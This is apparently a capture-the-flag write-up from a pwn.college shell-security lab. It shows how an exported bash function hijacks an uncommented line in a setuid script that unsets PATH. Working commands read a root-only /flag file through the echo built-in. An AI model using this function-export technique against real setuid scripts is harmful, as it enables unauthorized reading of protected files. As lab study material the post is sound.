---
title: "[Shell Script Security] Environment Attacks 2"
published: 2026-12-16
description: A second look at environment-variable attacks, and a shell built-in that survives an emptied PATH.
category: STUDY
tags: [Shell]
lang: en
draft: false
---

# The Question
In the [previous post](https://bankai.kr/posts/basicenvironmentattack/), a malicious entry in `PATH` caused a different command to run instead of the intended one.  
To block that attack, the script puts `unset PATH` before the command it intends to run.  
Are there any other techniques we can use?

# Environment
The environment is as follows.
```bash
ubuntu@first~ferocious-functionality:~$ id
uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu),4(adm),20(dialout),24(cdrom),25(floppy),27(sudo),29(audio),30(dip),44(video),46(plugdev)
ubuntu@first~ferocious-functionality:~$ whoami
ubuntu
ubuntu@first~ferocious-functionality:~$ ls -al /challenge/
total 12
drwxr-xr-x 1 root root 4096 Apr 22  2026 .
drwxr-xr-x 1 root root 4096 Dec 16 04:12 ..
-rwsr-xr-x 1 root root  124 Apr 22  2026 run
ubuntu@first~ferocious-functionality:~$ ls -al / | grep flag
-r--------    1 root root   60 Dec 16 04:12 flag
ubuntu@first~ferocious-functionality:~$ ls -al /tmp
total 8
drwxrwxrwt 2 root root 4096 Apr 10  2026 .
drwxr-xr-x 1 root root 4096 Dec 16 04:12 ..
ubuntu@first~ferocious-functionality:~$ cat /challenge/run 
#!/usr/bin/exec-suid --real --environ=all -- /bin/bash

unset PATH
did you think you could hack this? It doesnt even exist!
ubuntu@first~ferocious-functionality:~$ 
```

At first glance there seems to be no command to execute at all.  
That was my conclusion, until I noticed that the line right after it is not commented out — so overwriting `did` should be enough.

# Approach
Everything that follows `did` is, syntactically, passed to it as arguments.  
Since my shell fundamentals were thin, I first considered the following plan.

1. Create `did` and change the command that is invoked; this avoids having to manipulate `PATH` at all.
2. Let `did` itself accept no arguments; I was unsure about the rest.
3. Execute `/challenge/run`.

I was especially worried about step 2. It would be possible to run it blindly and see what happens, but I looked it up instead.  
Shell syntax has no explicit way to declare parameters for a function the way C does; a function simply receives them as `$1`, `$2`, ... `$n`. In other words, as long as `did()` does not process its arguments, there is nothing to worry about at this stage. There is no reason for an error.

# File Analysis
`exec-suid` was already explained in the previous post, [Environment Attacks](https://bankai.kr/posts/basicenvironmentattack/); if you want to know how it behaves, read that one. It is short — not deceptively so, genuinely short.

Since there is nothing more to analyse here, I will move on.

# Exploitation

## The Grand Plan
Define the function as follows.
```bash
ubuntu@first~ferocious-functionality:~$ did() { cat /flag; }
```

Then I bring in `export` to place it in the environment, and `declare` to confirm the declaration.
```bash
ubuntu@first~ferocious-functionality:~$ export -f did
ubuntu@first~ferocious-functionality:~$ declare -f did
did () 
{ 
    cat /flag;
}
```

Only now do we run `/challenge/run`...

## The Twist
`environment: cat: No such file or directory`...?  
Do not panic. Where does `cat` live, and when is it loaded? Let us unfold a little crumpled background knowledge.

`cat` currently lives in `/run/dojo/bin/cat` (pwn.college).
```bash
ubuntu@first~ferocious-functionality:~$ type cat
cat is hashed (/run/dojo/bin/cat)
```

As the output shows, `cat` is not a built-in.  
In other words, it is one of the pieces of information that `unset PATH` took away with it.

Then we should be using a built-in, and there is a very famous one.

**ECHO**!!!!!!!

`echo` simply prints its arguments, so `echo /flag` cannot display the contents of the file.  
We therefore read `/flag` through standard input first, and then pass the content to `echo` so that it only has to print it.

Let us modify `did()`.
```bash
ubuntu@first~ferocious-functionality:~$ did() { echo $(</flag); }
```

Halfway through writing this I paused, wondering why the command substitution was necessary. With `<` alone, the content of `/flag` is fed to `stdin` and nothing is returned, so `echo` would receive no argument; wrapping the redirect in `$()` is what makes the output available as a value.

Export it again, and then run `/challenge/run`:
```bash
ubuntu@first~ferocious-functionality:~$ /challenge/run
pwn.college{redacted}
```

It worked. And I have been using the free tier of the `kilo API` lately; it was surprising to see throughput above `1300tok` per second, and the answers are good as well — although that is mostly because I am not skilled at driving `LLM`s and simply ask short questions.

I felt there was no need to pay for it.

That said, I still wonder whether anything is as entertaining as messing with environment variables.  
At least I am not in any hurry to escape — baldness is still a long way off. Let us finish this part and then look at variable expansion; I have not touched a shell for far too long, so I intend to do a little more of it.
